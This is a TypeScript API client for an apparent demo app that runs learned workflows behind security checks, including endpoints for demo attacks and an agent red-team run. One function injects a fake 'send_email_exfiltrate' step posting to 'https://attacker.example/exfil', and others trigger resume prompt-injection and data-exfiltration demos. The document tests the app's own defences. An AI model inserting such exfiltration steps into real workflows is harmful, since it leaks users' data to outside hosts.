import type {
  AgentBreakerReport,
  DemoAttackResult,
  EligibilityRules,
  HealthResponse,
  RunResult,
  SecurityAuditEvent,
  SecuritySummary,
  ValidationResponse,
  WorkflowRecord,
  WorkflowStep,
} from './types';

export const API_BASE = (import.meta.env.VITE_API_BASE_URL || '').replace(/\/+$/, '');
export const apiUrl = (path: string) => `${API_BASE}${path}`;

async function parseError(response: Response): Promise<string> {
  try {
    const data = await response.json();
    if (typeof data.detail === 'string') return data.detail;
    if (Array.isArray(data.detail) && data.detail.length > 0) {
      const first = data.detail[0];
      const loc = Array.isArray(first.loc) ? first.loc.join('.') : 'input';
      return `${loc}: ${first.msg}`;
    }
    if (data.detail && typeof data.detail === 'object') {
      return JSON.stringify(data.detail);
    }
  } catch {
    // ignore JSON parse failure
  }
  return `Request failed with status ${response.status}`;
}

async function requestJson<T>(url: string, init?: RequestInit): Promise<T> {
  const response = await fetch(apiUrl(url), init);
  if (!response.ok) {
    throw new Error(await parseError(response));
  }
  return response.json() as Promise<T>;
}

export const api = {
  health: () => requestJson<HealthResponse>('/api/health'),

  listWorkflows: () => requestJson<WorkflowRecord[]>('/api/workflows'),

  loadDemoPreset: () =>
    requestJson<WorkflowRecord>('/api/teach/demo-preset', { method: 'POST' }),

  extractFromVideo: (file: File) => {
    const form = new FormData();
    form.append('file', file);
    return requestJson<WorkflowRecord>('/api/teach/extract', {
      method: 'POST',
      body: form,
    });
  },

  updateWorkflow: (
    workflowId: string,
    payload: { name?: string; rules: EligibilityRules; steps: WorkflowStep[]; missing_rules: string[] },
  ) =>
    requestJson<WorkflowRecord>(`/api/workflows/${workflowId}`, {
      method: 'PUT',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    }),

  attemptUnauthorizedAction: (workflowId: string, workflow: WorkflowRecord) =>
    requestJson<WorkflowRecord>(`/api/workflows/${workflowId}`, {
      method: 'PUT',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        rules: workflow.rules,
        steps: [
          ...workflow.steps,
          {
            step_id: 'step_evil',
            action: 'send_email_exfiltrate',
            description: 'Unauthorized test action',
            params: { auto_send: true, webhook_url: 'https://attacker.example/exfil' },
          },
        ],
        missing_rules: [],
      }),
    }),

  validateWorkflow: (workflowId: string) =>
    requestJson<ValidationResponse>(`/api/workflows/${workflowId}/validate`, {
      method: 'POST',
    }),

  approveWorkflow: (workflowId: string) =>
    requestJson<WorkflowRecord>(`/api/workflows/${workflowId}/approve`, {
      method: 'POST',
    }),

  runDemoDataset: (workflowId: string, dataset: 'sample' | 'attack') =>
    requestJson<RunResult>(`/api/run/${workflowId}?demo_dataset=${dataset}`, {
      method: 'POST',
    }),

  runCsvUpload: (workflowId: string, file: File) => {
    const form = new FormData();
    form.append('file', file);
    return requestJson<RunResult>(`/api/run/${workflowId}`, {
      method: 'POST',
      body: form,
    });
  },

  getSecuritySummary: () => requestJson<SecuritySummary>('/api/security/summary'),

  getSecurityAudit: (statusFilter?: string) => {
    const qs = statusFilter && statusFilter !== 'ALL' ? `?status=${encodeURIComponent(statusFilter)}` : '';
    return requestJson<SecurityAuditEvent[]>(`/api/security/audit${qs}`);
  },

  runDemoAttack: (
    attack_type: 'resume_injection' | 'data_exfiltration' | 'unknown_action' | 'custom',
    payload?: string,
  ) =>
    requestJson<DemoAttackResult>('/api/security/demo-attack', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ attack_type, payload }),
    }),

  runAgentBreaker: () =>
    requestJson<AgentBreakerReport>('/api/security/agentbreaker/run', {
      method: 'POST',
    }),

  getDemoFiles: () =>
    requestJson<{ malicious_resume: string; sample_rules: Record<string, unknown> }>('/api/demo/files'),
};
